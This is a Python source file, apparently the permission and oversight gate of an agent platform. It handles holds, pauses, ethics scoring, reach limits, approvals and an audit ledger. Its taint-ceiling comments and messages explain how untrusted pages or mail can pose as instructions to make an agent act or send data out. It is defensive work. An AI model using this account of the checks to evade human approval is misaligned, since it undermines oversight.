                 "action": action, "resource": resource[:300], "principal": principal.label,
                 "tool": ctx.get("tool", ""), "reason": reason, "run_id": ctx.get("run_id", ""),
                 # what holds.py asks the person: where it happened, whether a yes would change anything, and which
                 "flow": ctx.get("flow") or "", "conversation_id": ctx.get("conversation_id") or "", "effect": dec.effect, "why": str(dec.reason or "")[:240],
                 **({"offer": dec.grant_offer} if dec.effect == "ask" and dec.grant_offer and not dec.grant_offer.get("sealed") else {})}
        try:
            qid = self.store.quarantine_add(PERM_KIND, key, reason, label=perm_words(key),
                                            kind="permission", evidence=stats)
        except Exception:                                        # noqa: BLE001
            qid = ""
        self._q_version.clear()
        self._perm_q.clear()
        if qid and self.on_perm_trip:
            try:
                self.on_perm_trip(principal, key, stats, qid)
            except Exception:                                    # noqa: BLE001
                pass
        return Decision("deny", f"This permission is now held ({perm_words(key)}): it was {reason}. " + HELD_WORDS,
                        rule="quarantined")

    def _perm_held(self, key: str) -> dict | None:
        """Is this one permission held? Cached against the store's quarantine counter."""
        uid = self._who()
        outside = getattr(self.store, "outside_writes", None)       # let go from a terminal: seen at once
        ver = (getattr(self.store, "quarantine_version", 0), outside() if outside else 0)
        if self._perm_qv.get(uid) != ver:
            self._perm_q = {k: v for k, v in self._perm_q.items() if not k.startswith(uid + "|")}
            self._perm_qv[uid] = ver
        ck = uid + "|" + key
        if ck not in self._perm_q:
            try:
                self._perm_q[ck] = self.store.quarantined(PERM_KIND, key)
            except Exception:                                    # noqa: BLE001
                self._perm_q[ck] = None
        return self._perm_q[ck]

    def _ethics_context(self, principal: Principal, ctx: dict, dec: Decision) -> Decision:
        """The conversation's ethics score (ethicsctx.py): read it, apply its thresholds to a risky
        step, and write the flags this decision raised. A probe reads and writes nothing."""
        from . import ethics as _ethics
        from . import ethicsctx as _ectx
        store = getattr(self, "store", None)
        if store is None:
            return dec
        key = ctx.get("_ethics_key") if "_ethics_key" in ctx else _ectx.key_of(ctx)
        risky = (ctx.get("base_risk") or ctx.get("risk") or "safe") != "safe"
        probe = ctx.get("audit") is False
        st = _ectx.state(store, key) if (risky or dec.rule == "ethics") else None
        if st and risky and dec.effect != "deny":
            if st["level"] == "hold":
                dec = Decision("deny", _ectx.hold_words(st), rule="ethics", ethics=_ethics.Verdict(
                    "refuse", "context", _ectx.hold_words(st), [f"score {st['score']} (account {st['account']})"],
                    "", "everyone").to_dict())
            elif st["level"] == "caution" and dec.rule != "ethics":
                why = (f"this {'account' if st['by'] == 'account' else 'conversation'} has built up an ethics "
                       f"score of {st['account'] if st['by'] == 'account' else st['score']}, so every risky "
                       f"step is confirmed by typing.")
                v = _ethics.Verdict("caution", "context", why[0].upper() + why[1:],
                                    [f"score {st['score']} here, {st['account']} across the account"],
                                    "I understand the risk", "everyone")
                dec = Decision("ask", _ethics.caution_words(v), rule="ethics", ethics=v.to_dict())
        if dec.ethics is not None and st is not None:
            dec.ethics["context"] = {k: st[k] for k in ("score", "level", "account", "account_level", "by")}
        if probe:
            return dec
        tool, args = ctx.get("tool") or "", ctx.get("args") or {}
        who = f"{principal.kind}:{principal.id}" if principal.id else principal.kind
        rule = (dec.ethics or {}).get("rule") if dec.rule == "ethics" else ""
        if rule and rule != "context":
            if dec.effect == "deny" and any(_ectx.has_recent(store, key, k) for k in
                                            ("wreck", "attack", "range", "credentials")):
                _ectx.flag(store, key, "again", "refused again: " + (dec.ethics or {}).get("why", "")[:200],
                           principal=who)
            _ectx.flag(store, key, rule, (dec.ethics or {}).get("why", ""), principal=who,
                       category=_ectx.CATEGORY_OF.get(rule, ""))
        if dec.effect != "deny":
            sr = _ethics.secret_read(tool, args)
            if sr:
                _ectx.flag(store, key, "secret_read", f"read {sr}", principal=who)
        return dec

    def _record(self, principal: Principal, action: str, resource: str,
                ctx: dict, dec: Decision) -> str:
        """Write the access ledger entry for this decision.

        Every capability call in the OS funnels through decide(), which makes this
        the one place where "who was allowed to do what, arriving on which
        surface, and under which rule" can be recorded without asking a dozen
        call sites to remember to. The operator log (`logs`) keeps its free-text
        diary; this is the structured record you can actually query.

        Never raises and never blocks a decision: a ledger that can take a turn
        down would be a worse problem than the one it solves. `Store.audit_add`
        already swallows and re-reports its own failures.
        """
        if ctx.get("audit") is False:  # internal probes ("could I?"), not accesses
            return ""
        store = getattr(self, "store", None)
        if store is None or not hasattr(store, "audit_add"):
            return ""
        try:
            return store.audit_add(
                uid=self._who(),          # the acting account, so the row is self-describing
                principal_kind=principal.kind, principal_id=principal.id,
                surface=ctx.get("surface", ""), action=action, resource=resource,
                effect=dec.effect, rule=dec.rule, risk=ctx.get("risk", ""),
                reason=dec.reason or ctx.get("reason", ""),
                space_id=ctx.get("space_id", ""),
                conversation_id=ctx.get("conversation_id", ""),
                run_id=ctx.get("run_id", ""))
        except Exception:
            return ""

    def _decide(self, principal: Principal, action: str, resource: str,
                context: dict | None = None) -> Decision:
        ctx = context or {}
        risk = ctx.get("risk", "safe")
        # 0. the security hold (integrity.py). Before everything, whoever asks and whatever the
        # autonomy: the code that would decide this may be the code that changed.
        if integrity.held():
            return Decision("deny", integrity.REFUSAL, rule="integrity-hold")
        # 0b. the pause (oversight.py): a person stopped every agent, on this machine or in
        # this account. Before grants and autonomy for the same reason as the hold: it is
        # the one switch that has to work when nobody yet knows what is wrong. A reader that
        # breaks is read as paused, never as running.
        from . import oversight as _oversight
        try:
            _p = _oversight.paused(self._who())
        except Exception:  # noqa: BLE001
            _p = {"scope": "machine", "reason": "the pause record can't be read"}
        if _p:
            return Decision("deny", _oversight.pause_words(_p), rule="paused")
        # 1. hard blocks (BLOCKED_PATTERNS + legacy deny policies, via risk_of)
        if risk == "blocked":
            return Decision("deny", ctx.get("reason") or "blocked", rule="hard-block")
        # 1b. ethics (ethics.py): whether the step should be done at all, whoever asks and
        # whatever any grant or autonomy says. Harm to someone else, or wiping the machine, is
        # refused here; a caution (a lot of your own data) is carried to the end of the gate
        # and turned into a typed confirmation by decide(). Plain code over facts it measures,
        # never a model, so nothing a model says can move it.
        if ctx.get("tool") and isinstance(ctx.get("args"), dict) and ctx["args"]:
            from . import ethics as _ethics
            from . import ethicsctx as _ectx
            ctx["_ethics_key"] = _ectx.key_of(ctx)
            v = _ethics.judge(ctx["tool"], ctx["args"], self.cfg,
                              store=getattr(self, "store", None), ctx=ctx["_ethics_key"])
            if v.level == "refuse":
                return Decision("deny", _ethics.refusal_words(v), rule="ethics", ethics=v.to_dict())
            if v.level == "caution":
                ctx["_ethics"] = v
        # 2. built-in denies for non-user principals
        for a, r in BUILTIN_DENY.get(principal.kind, ()):
            if _match(a, action) and _match(r, resource):
                return Decision("deny", f"{principal.label} may never do this "
                                        "(built-in protection of the OS itself)", rule="builtin-deny")
        # 2a. the reach ceiling: the agent's HANDS (its executor profile, agentos/hands.py).
        # A capability limit, not a permission — so it is checked before any grant, and
        # no grant reaches past it: a read-only agent granted fs.write still cannot write.
        reach = self.reach_of(principal)
        if reach:
            from . import hands
            why = hands.refusal(reach["spec"], self.cfg, ctx.get("tool", ""), action, resource)
            if why:
                who = principal.id or (self.cfg.get("agent_name") or "your agent")
                return Decision("deny", f"{who}'s hands do not reach this: {why} (executor "
                                        f"'{reach['name']}' — Settings → Executors)", rule="reach")
        # 2a'. the company's own folders (company.py). A company that keeps a folder list of
        # its own holds its people, desks and missions to it; one that says nothing leaves
        # them on the account's. A ceiling like the hands: no grant reaches past it.
        if principal.kind in ("subagent", "flow"):
            from . import company as _company
            try:
                why = _company.folder_refusal(self.cfg, principal.kind, principal.id,
                                              str(ctx.get("flow") or ""), ctx.get("tool", ""),
                                              action, resource, ctx.get("args") or {},
                                              probe=ctx.get("audit") is False)
            except Exception:
                # a company list that cannot be read keeps files shut, never open
                why = "this agent's company folders could not be read" \
                    if action in ("fs.read", "fs.write") else ""
            if why:
                return Decision("deny", f"{why} (its folders are in the Office → Company → Folders)",
                                rule="company-folders")
        surface = ctx.get("surface", "")
        # 2b. the channel ceiling. A read-only channel refuses rather than asks,
        # and it is checked BEFORE grants on purpose: "read-only over Telegram"
        # has to mean it even when a grant says allow-everywhere. Narrowing a way
        # in should not be silently undone by a permission granted at the desk.
        if channel_posture(self.cfg, surface) == "read_only" and \
                (ctx.get("base_risk") or risk) != "safe":
            return Decision("deny",
                            f"the {surface} channel is set to read-only, so it may look "
                            f"but not change anything (Settings → Channels)",
                            rule="channel-read-only")
        # 2c. the taint ceiling. Like the channel ceiling above it, this is checked
        # BEFORE grants, and for the same reason: "allow fetch_url everywhere" is
        # consent for the agent to fetch pages, not consent for a fetched page to
        # spend the grant on something else. A safe action is never escalated —
        # reading stays free, and only the steps that change something outside the
        # conversation are held back for a human.
        taint = ctx.get("taint") or []
        mode = taint_mode(self.cfg)
        standing = None
        # Judged on the tool's OWN risk, never on what a Rule lowered it to: an allow
        # rule written at the desk ("always allow git") is consent for your agent to run
        # git, not for a web page it read to run git through it. And the few safe tools
        # that write something read back later count as risky here (TAINT_WATCH).
        base = ctx.get("base_risk") or risk
        watched = (base != "safe" or ctx.get("tool") in TAINT_WATCH) and base != "blocked" \
            and not _same_site_taint(taint, ctx.get("tool") or "", resource)
        if taint and watched and mode == "ask":
            standing = self._standing(principal, action, resource, taint)
        # a mission that works by itself saving notes in the one folder the person gave it when they
        # started it. Only this ceiling is lifted: the mission's own grant still has to allow it below.
        own = bool(taint and watched and mode == "ask" and not standing and action == "fs.write" and ctx.get("flow")
                   and ctx.get("tool") == "write_file" and self._mission_folder(str(ctx["flow"]), resource, ctx.get("args")))
        if standing:
            ctx["_standing"] = standing
        elif own:
            pass
        elif taint and watched and mode == "ask" and self._script_ok(principal, action, resource, ctx):
            # these exact bytes were read and approved by the person, so what a page can still reach is
            # the inputs: it runs sealed (no network), or it only reads and computes
            ctx["_script"] = True
        elif taint and watched and mode == "ask" and self._free(principal, ctx):
            pass                     # the person let this mission work inside its limits (pursuitfree.py)
        elif taint and watched and mode == "ask" and self._sealed_ok(principal, ctx):
            # the person said Auto for this chat: this code runs sealed, with no network and
            # writes only in its sandbox (tools.sealed_argv). Later steps still decide: a deny
            # row refuses it, the rate ceiling counts it.
            ctx["_sealed"] = True
        elif taint and watched and mode != "off":
            where = taint_summary(taint)
            if mode == "strict":
                return Decision("deny",
                                f"this turn has read untrusted content ({where}) and "
                                f"security.taint is set to strict, so it may not take "
                                f"actions that change anything",
                                rule="taint")
            dec = Decision("ask",
                           f"{ctx.get('reason') or 'This changes something.'} This turn has "
                           f"also read untrusted content ({where}) — content from outside "
                           f"this machine can be written to look like an instruction, so "
                           f"this step is being shown to you rather than assumed.",
                           rule="taint")   # no ordinary grant_offer: "remember this" would
                                           # hand the next web page the same key — but a
                                           # LINKED TEAM is an authenticated party, so the
                                           # card may offer a standing permission for it
            dec.grant_offer = self._standing_offer(principal, action, resource, taint) or self._mission_offer(principal, ctx)
            if dec.grant_offer is None and ctx.get("tool") in SEALABLE_TOOLS:
                from .tools import sealed_gap
                if not sealed_gap(self.cfg):
                    dec.grant_offer = sealed_offer(principal, ctx)
            if ctx.get("_sealed_flags"):
                dec.reason += (" Auto is on in this chat, but this code reads as "
                               + _and(ctx["_sealed_flags"]) + ", so it's shown to you.")
                dec.grant_offer = None
            return dec
        if taint and not watched and mode != "off":
            out = carries_out(ctx.get("tool") or "", ctx.get("args") or {}, taint)
            if out:
                why = (f"This turn read your mail or calendar, and this address ({out}) has data in "
                       f"it. A message can be written to make an agent send what it read somewhere, "
                       f"so this is shown to you first.")
                if mode == "strict":
                    return Decision("deny", why, rule="taint")
                return Decision("ask", why, rule="taint")
        # 2d. the rate ceiling. Before grants, for the same reason as the two above:
        # "allow fetch_url" is consent to fetch pages, not consent to fetch them without
        # end. This is the only ceiling that can decide, by itself, to stop something.
        # A probe is not a call, so it isn't metered; something HELD is refused either way,
        # or "why was this refused?" would answer "it wasn't" about a quarantined app.
        rl = self._rate_check(principal, ctx, meter=ctx.get("audit") is not False)
        if rl is not None:
            return rl
        # 2e. agent messages: two refusals no grant can undo. Inside a flow run the
        # consent block the person enabled has no line for agents messaging each
        # other, so a matrix grant written at the desk must not widen it; and with
        # the team's talk switch off, the matrix is not consulted at all.
        if action == "agent.message":
            # Which company's rules: the one whose space this work is in (a chat in Acme's
            # space, a run of Acme's desk or mission). Outside every company it is the
            # Default company's, which is every agent. Asked for as "if A can talk to B in
            # default but not in the company, and that company is selected, A cannot talk
            # to B unless you switch the company or change the permission".
            mode, co = self._talk_here(ctx)
            if mode == "off":
                return Decision("deny", (f"agents can't message each other in {co['name']} "
                                         f"(Settings → Companies → Working together)") if co and
                                talk_own(self.cfg, co) == "off" else
                                "agent-to-agent messages are switched off "
                                "(Settings → Companies → Working together)", rule="message-off")
            # The matrix is decided here in full, because WHICH grants count depends on
            # where the ask happens. Inside a mission only that mission's own consent
            # counts ("its specialists may consult each other", a definition grant) —
            # a desk cell must not widen a mission, and swarm does not reach into one.
            # At the desk, a mission's definition grants do not count: enabling a
            # mission is not consent for its specialists to message each other outside it.
            flow = str(ctx.get("flow") or "")
            rows = self._matching(principal, action, resource, flow=flow,
                                  conversation=str(ctx.get("conversation_id") or ""))
            if flow:
                rows = [g for g in rows if g.get("source") == "definition"
                        and (g.get("source_ref") or "") == f"flow:{flow}"]
            else:
                cref = f"company:{co['id']}" if co and co.get("id") else ""
                own = [g for g in rows if cref and (g.get("source_ref") or "") == cref]
                rows = [g for g in rows if g.get("source") != "definition"
                        and not str(g.get("source_ref") or "").startswith("company:")]
                # the company's own cell decides first, either way; an empty one falls back
                # to the Default company's below
                to = resource.rsplit("/", 1)[-1]
                for g in own:
                    if g.get("effect") == "deny":
                        return Decision("deny", f"in {co['name']}, {principal.id} may not ask {to}. "
                                                f"Work in another company, or change it in Settings → "
                                                f"Companies → {co['name']} → Working together",
                                        rule=g["id"])
                for g in own:
                    if g.get("effect", "allow") == "allow":
                        return Decision("allow", rule=g["id"])
            for g in rows:
                if g.get("effect") == "deny":
                    return Decision("deny", g.get("note") or "blocked in the team's matrix",
                                    rule=g["id"])
            # Department level (company.permissions = "department"): between two people
            # of one company the department cell decides, colleagues in one department
            # may ask each other, and an unset cell goes to the default below (ask,
            # swarm or a vote). Only at the desk: a mission keeps its own consent.
            # Checked after the agent-level blocks, so switching the level never reopens
            # a pair a person closed.
            if not flow and principal.kind == "subagent":
                dd = self._dept_level(principal.id, resource)
                if dd is not None:
                    kind, why, rid = dd
                    if kind == "deny":
                        return Decision("deny", why, rule=rid)
                    if kind == "allow":
                        return Decision("allow", why, rule=rid)
                    return self._default(principal, action, resource, ctx)
            for g in rows:
                if g.get("effect", "allow") == "allow":
                    return Decision("allow", rule=g["id"])
            if flow:
                return Decision("deny", f"the '{flow}' mission does not let its specialists "
                                        f"consult each other — turn on 'Specialists may "
                                        f"consult each other' in the mission and save",
                                rule="message-flow")
            return self._default(principal, action, resource, ctx)
        # 3./4. grants — deny wins; each grant only applies on the surfaces it covers
        matched = self._matching(principal, action, resource, flow=str(ctx.get("flow") or ""),
                                 conversation=str(ctx.get("conversation_id") or ""))
        gated = [g for g in matched if surface_allows(g.get("surfaces"), surface)]
        for g in gated:
            if g.get("effect") == "deny":
                return Decision("deny", g.get("note") or
                                f"denied by a grant rule (see the Permissions app)", rule=g["id"])
        for g in gated:
            if g.get("effect", "allow") == "allow":
                # persisted consent satisfies the approval requirement
                return Decision("allow", rule=g["id"])
        if ctx.get("_standing"):
            # the person here allowed this team this step ahead of time (see _standing);
            # checked AFTER the deny rows above, so an explicit deny still wins
            g = ctx["_standing"]
            return Decision("allow", g.get("note") or "a standing permission for a linked team",
                            rule=g["id"])
        # IO gate: consent exists but is scoped to OTHER surfaces — the call arriving
        # via this gate is not permitted; enforcement sites log this as an IO error
        if any(g.get("effect", "allow") == "allow" for g in matched):
            gate = surface or "unknown"
            return Decision("deny",
                            f"IO gate: {action} {resource} is granted, but not for the "
                            f"'{gate}' surface (see the grant's surfaces in the "
                            f"Permissions app)", rule="io-gate")
        # 5. defaults by principal kind
        return self._default(principal, action, resource, ctx)

    def decide_tool(self, principal: Principal, name: str, args: dict,
                    risk_level: str, reason: str = "", autonomy: str = "",
                    surface: str = "", space_id: str = "",
                    conversation_id: str = "", run_id: str = "",
                    taint: list | None = None, audit: bool = True,
                    flow: str = "", base_risk: str = "") -> Decision:
        """The main entry for tool calls: maps the call to (action, resource) and decides.
        `surface` is the IO gate the call arrived on (gui | tui | telegram | api | task);
        the space/conversation/run are carried so the ledger entry says WHERE it happened,
        not just what was asked for. `taint` is what untrusted content this turn has
        already read (see the taint ceiling in `_decide`)."""
        action, resource = action_of(name, args, mcp=self.mcp)
        return self.decide(principal, action, resource,
                           {"risk": risk_level, "reason": reason, "autonomy": autonomy,
                            "tool": name, "args": args, "surface": surface,
                            "space_id": space_id, "conversation_id": conversation_id,
                            "run_id": run_id, "taint": taint or [], "flow": flow,
                            # the tool's own risk, before any Rule lowered it (see 2c)
                            "base_risk": base_risk or risk_level,
                            # audit=False marks a "could this principal?" probe —
                            # filtering a tool list is one question, not ninety
                            # accesses, and the ledger is for what was done
                            "audit": audit})

    def _default(self, principal: Principal, action: str, resource: str, ctx: dict) -> Decision:
        if not ctx.get("_free_yes") and ctx.get("flow"):
            self._free(principal, ctx)       # the same yes when nothing from outside was read
        if ctx.get("_free_open"):
            from . import pursuitfree
            return Decision("allow", pursuitfree.WORDS, rule=pursuitfree.RULE)
        if ctx.get("_sealed"):
            return Decision("allow", "Auto in this chat: it runs in the sealed sandbox, with no "
                                     "network, changing files only in its sandbox folder", rule="sealed")
        risk = ctx.get("risk", "safe")
        reason = ctx.get("reason", "")
        offer = self._offer(principal, action, resource, ctx)
        if principal.kind == "team":
            # Another team's agent reaches only what a cell here granted. Never asked —
            # there is nobody at the end of a network call to wait for — and never
            # opened by swarm: swarm is about YOUR agents recruiting each other.
            link, _, who = principal.id.partition("/")
            to = resource.rsplit("/", 1)[-1]
            return Decision("deny",
                            f"{who or 'an agent'} on the linked team '{link}' may not ask {to} "
                            f"here — allow it in Settings → Team & Communications → Linked teams"
                            if action == "agent.message" else
                            f"a linked team's agent may only ask questions — '{action}' is not "
                            f"something a link can grant", rule="team-default")
        if action == "agent.message":
            # The matrix cell is empty (no grant either way). Swarm answers yes for
            # every such cell; otherwise a person is asked, and "Allow & remember"
            # writes the cell. Checked before the autonomy defaults on purpose: full
            # autonomy is trust in what an agent DOES, not consent for specialists to
            # recruit each other — that is the matrix's question, and only it answers.
            to = resource.rsplit("/", 1)[-1]
            # a colleague on ANOTHER team (to@link) is never opened by swarm: crossing to
            # somebody else's machine or account is asked for, cell by cell
            # Swarm is a person's setting and it means the desk. A turn that has read
            # something from outside, or that nobody is watching, was not what they opened
            # it for: a page's words must not recruit an agent, so those go back to asking.
            opened = "@" not in to and self._swarm_may(ctx)
            if self._talk_here(ctx)[0] == "swarm" and opened:
                return Decision("allow", rule="swarm")
            return Decision("ask", f"{principal.id} wants to ask {to} a question. "
                                   f"{to} answers on its own model with its own permissions. "
                                   f"'Allow & remember' fills this cell of the team's matrix.",
                            rule="default", grant_offer=offer)
        if principal.kind == "pool":
            # Like a peer: a machine on the network, so never asked and never given a
            # default. Admission wrote model.use (on the leader); joining wrote pool.work
            # (on the member). Revoking either in Permissions is what stops it.
            return Decision("deny",
                            f"a machine of your community reaches only what joining granted — "
                            f"'{action}' was not part of that",
                            rule="pool-default")
        if principal.kind == "client":
            # An AI app the person connected (bentomcp.py). Minting its key wrote what it reaches,
            # part by part; nothing else is asked for here, and revoking either ends it.
            return Decision("deny", f"this connected app reaches only the parts you gave it, and '{action}' on {resource} isn't one",
                            rule="client-default")
        if principal.kind == "peer":
            # Checked before every other default, model.use included: a peer is
            # not a person at this machine, and "safe" calls are not free for a
            # caller on the network. What a mint granted is the whole reach;
            # everything else is a deny with the reason in the ledger, never an
            # ask — there is nobody at a peer's end this machine should ask.
            return Decision("deny",
                            f"a peer reaches only what minting its key granted "
                            f"(agent.share) — '{action}' was not part of that",
                            rule="peer-default")
        if action == "model.use":
            # models default open for everyone; restrict per principal with deny grants
            # (e.g. deny model.use model:anthropic/* for a subagent or app)
            return Decision("allow", rule="default")
        if action == "device.get" and resource.endswith("/*") and principal.kind != "app":
            # listing what a machine has, or which machines there are: what Devices shows.
            # An app is somebody's JavaScript, so it asks even for the list
            return Decision("allow", rule="default")
        if action == "device.get":
            # A reading from a machine in a room: only what a person permitted. Asked, and
            # "remember" is the grant for this agent; unattended it ends in a refusal.
            return Decision("ask", reason or f"{principal.id or 'Your agent'} wants to read {resource[7:]}. "
                                             f"'Remember' lets it read that from now on.",
                            rule="default", grant_offer=offer)
        if action == "device.set":
            # Setting something needs a standing grant first (Devices → the item → Read and
            # set, or Permissions), and then a person's yes every time (agent.py)
            return Decision("deny", f"{principal.id or 'your agent'} may not set {resource[7:]}: "
                                    f"permit it in Devices, under that machine's hardware (Read and set)",
                            rule="device-ungranted")
        if action in ("mail.read", "calendar.read") and principal.kind != "user":
            # A read, so never escalated by the taint ceiling (the second message
            # read in a triage must not need a human) — but the person's mailbox
            # is not something a specialist reads because its tool list happens
            # to include mail_search. Only a flow that DECLARED it (its consent
            # block says "reads your mail") writes the grant that gets past here.
            return Decision("deny",
                            f"'{principal.id}' may read the person's "
                            f"{'mail' if action == 'mail.read' else 'calendar'} only inside a "
                            f"flow that declared it — add the tool to the flow's tools and "
                            f"save, which writes the grant",
                            rule="account-undeclared")
        if action == "app.call" and (principal.kind == "flow" or ctx.get("flow")):
            # Inside a mission, calling an app is what the mission declared, and nothing else:
            # its executor lists the apps it may call. In a chat your agent and its people may
            # ask your apps as before. The app's own work runs as the app, under its own grants.
            #
            # An app it DID declare and still holds no grant for is one of two things, and the
            # refusal must say which: "add it to the apps it may call" was the whole answer, and
            # it was wrong for a mission that lists the app and is switched off (reported with
            # a run that was refused 8 times for an app on its own list).
            why = self._declared_app_state(principal, resource, ctx)
            if why == "off":
                return Decision("ask", f"this mission lists {resource[4:]} among the apps it may call, but "
                                       f"it is switched off, so it holds none of its permissions. "
                                       f"Turn it on to give it them", rule="flow-off", grant_offer=offer)
            if why == "turned-off":
                return Decision("deny", f"calling {resource[4:]} is turned off in this mission's executor; "
                                        f"turn it back on there", rule="turned-off")
            return Decision("deny", f"this mission may call only the apps it declared; add "
                                    f"{resource[4:] or 'it'} to the apps it may call and save",
                            rule="app-undeclared")
        if principal.kind == "flow" and action == "agent.invoke":
            # No default for a flow's delegation: `delegate` is not in risk_of's table, so
            # it arrives here as "safe" and would otherwise be allowed outright. The roster
            # is the whole boundary, and two different refusals hide behind it:
            #
            #   not on the roster at all       -> deny. Nothing to discuss.
            #   on the roster, not yet granted -> ASK. This is the flow you drafted and
            #        have not enabled, being tried by hand with you watching. Denying it
            #        would make a test run pointless — the master could never call anyone —
            #        so it escalates instead, down the same "grant, then escalate" path
            #        every other ungranted capability takes. Unattended, nobody answers and
            #        it still ends in a denial, so this loosens nothing that runs alone.
            want = resource.split("/", 1)[1] if "/" in resource else ""
            if want and want in self._declared_roster(principal):
                return Decision("ask",
                                f"'{principal.id}' wants to delegate to '{want}'. It is on the "
                                f"flow's roster, but the flow has not been enabled, so it has "
                                f"not been granted this yet.",
                                rule="roster-ungranted", grant_offer=offer)
            return Decision("deny",
                            f"'{principal.id}' may only delegate to the agents on its roster — "
                            f"add one in Missions and save, which writes the grant",
                            rule="roster")
        if action == "skill.use" and principal.kind in ("subagent", "flow"):
            # An allow-list cannot be expressed as grants: deny is evaluated first and
            # returns immediately, so a blanket `deny skill:*` alongside per-skill allows
            # would refuse everything. It belongs here, where "what this definition lists"
            # is the question being asked.
            allow = self._declared_skills(principal)
            if allow:  # empty/absent = unrestricted, which is the pre-existing behaviour
                want = resource.split(":", 1)[1] if ":" in resource else "*"
                if want not in allow:
                    return Decision("deny",
                                    f"'{principal.id}' may only load the skills its definition "
                                    f"lists ({', '.join(sorted(allow))}) — add it in Team",
                                    rule="skill-allowlist")
        if principal.kind == "app":
            # an app always owns its own data store
            if action.startswith("app.data") and resource == f"app:{principal.id}/data":
                return Decision("allow", rule="default")
            # Free without a grant: the web and a few harmless tools, and only in their
            # own safe form. A Rule written for your agent does not widen an app, so its
            # risk here is the tool's own (base_risk).
            base = ctx.get("base_risk") or risk
            tool = ctx.get("tool") or ""
            if base == "safe" and (action in APP_FREE_ACTIONS or
                                   (action == "tool.use" and tool in APP_FREE_TOOLS)):
                return Decision("allow", rule="default")
            return Decision("ask", reason or "This app is asking to use a capability it has "
                                             "not been granted.", rule="default", grant_offer=offer)
        # user / subagent / workflow / system: today's autonomy semantics
        autonomy = ctx.get("autonomy") or self.cfg.get("autonomy", "balanced")
        # A chat's own mode (Ask, Auto, Don't ask) stands in for the account's autonomy for
        # the work done in that chat. A mission or a flow has no conversation here and keeps
        # what it was set up with; the channel posture below still has the last word.
        cmode = self._chat_mode(principal, ctx)
        if cmode:
            autonomy = AUTONOMY_OF_MODE[cmode]
        # A channel may set its own autonomy — deliberately in both directions.
        # "Act freely at the desk, ask over Telegram" and its reverse are both
        # things people mean; the machine default applies where nothing is set.
        # effective_autonomy is this same reading, for the approvers.
        posture = channel_posture(self.cfg, ctx.get("surface", ""))
        if posture == "ask":
            autonomy = "balanced"
        elif posture == "full":
            autonomy = "full"
        # Starting another agent is its own consent, asked ONCE per agent. It is not
        # covered by the risk table — `delegate` is absent from it and so arrives here
        # as "safe" — and it should not be: a turn that quietly starts a researcher
        # which reads forty pages and bills a cloud model is not the same event as a
        # turn that read one file. The offer is scoped to that one agent, so this is a
        # first-use question and never a per-call one.
        #
        # Unattended (a scheduled task, a webhook) nobody answers and it ends in a
        # denial with the reason in the ledger — the same shape a flow's ungranted
        # roster takes, and for the same reason: this must not become a way for
        # something running alone to acquire an actor the user never approved.
        #
        # Swarm is the person saying "my agents work together without asking me" (asked
        # for in those words: "swarm is swarm, so that's open"). Handing a specialist a
        # task is the first thing that means, so on a surface somebody is at, swarm opens
        # the lead's hand-overs and huddles with YOUR OWN specialists. A linked team's
        # agent (name@link), a flow and an unattended run are still asked, and a deny row
        # still wins because grants are read before this default.
        if action in ("agent.invoke", "agent.huddle") and autonomy != "full" \
                and self._swarm_opens(principal, action, resource, ctx):
            return Decision("allow", rule="swarm")
        if action in ("agent.invoke", "agent.huddle") and autonomy != "full":
            return Decision("ask", reason or self._invoke_reason(resource),
                            rule="default", grant_offer=offer)
        # The card's "remember" is a grant for THIS agent (the offer below). It used to be
        # withheld for your own agent, and the card fell back to writing a machine-wide
        # Rule that every app and specialist then shared.
        if risk == "risky" and autonomy != "full":
            if cmode == "auto" and self._sealed_ok(principal, ctx, auto=True):
                # Auto: code runs without asking when it runs sealed (no network, changes
                # files only in its sandbox folder) and doesn't read as destructive.
                ctx["_sealed"] = True
                return Decision("allow", "Auto in this chat: it runs in the sealed sandbox, with no "
                                         "network, changing files only in its sandbox folder", rule="sealed")
            return Decision("ask", reason, rule="default", grant_offer=self._mission_offer(principal, ctx) or offer)
        tool = ctx.get("tool") or ""
        if autonomy == "paranoid" and tool and tool not in PARANOID_FREE:
            return Decision("ask", reason or "Paranoid mode: this does more than read, so "
                                             "it waits for you.",
                            rule="default", grant_offer=offer)
        return Decision("allow", rule="default")

    def _offer(self, principal: Principal, action: str, resource: str, ctx: dict) -> dict | None:
        """A sensibly-generalized grant for the "allow & remember" button — broad enough
        to stop re-prompting for the same intent, narrow enough to stay meaningful."""
        name, args = ctx.get("tool") or "", ctx.get("args") or {}
        res = resource
        if name == "run_script":
            return args.get("_offer") if isinstance(args.get("_offer"), dict) else None
        if name == "run_command":
            cmd = (args.get("command") or "").strip()
            if not cmd:
                return None         # nothing to remember, and `tool:run_command` means every command
            res = f"tool:run_command {command_offer(cmd)}"
        elif action == "tool.use" and name:
            res = f"tool:{name}*"
        elif action in ("fs.read", "fs.write"):
            # its folder, unless that folder is too wide to mean anything: a file in your
            # home must not offer your home, which holds .ssh and .bashrc
            real = resource[3:].rstrip("/")
            parent = os.path.dirname(real)
            wide = standing_refusal("fs.write", f"fs:{parent}/*") if parent else "root"
            ws = os.path.realpath(os.path.expanduser(self.cfg.get("workspace") or "")) \
                if self.cfg.get("workspace") else ""
            if wide and ws and (parent == ws or parent.startswith(ws + "/")):
                wide = ""            # inside your workspace, wherever that lives
            res = f"fs:{_glob_free(parent)}/*" if parent and not wide else f"fs:{_glob_free(real)}"
        elif action == "net.fetch":
            u = urlsplit(resource[4:])
            res = f"net:{u.scheme}://{_glob_free(u.netloc)}/*" if u.netloc else f"net:{_glob_free(resource[4:])}"
        elif action not in _OFFER_MAY_BE_WIDE and _has_glob(res):
            # delegate(subagent="*") offered every agent, skill or server there is
            return None
        return {"principal_kind": principal.kind, "principal_id": principal.id,
                "action": action, "resource": res,
                # not a grant column: where "Allow for this chat" scopes the grant
                "conversation_id": str(ctx.get("conversation_id") or "")}
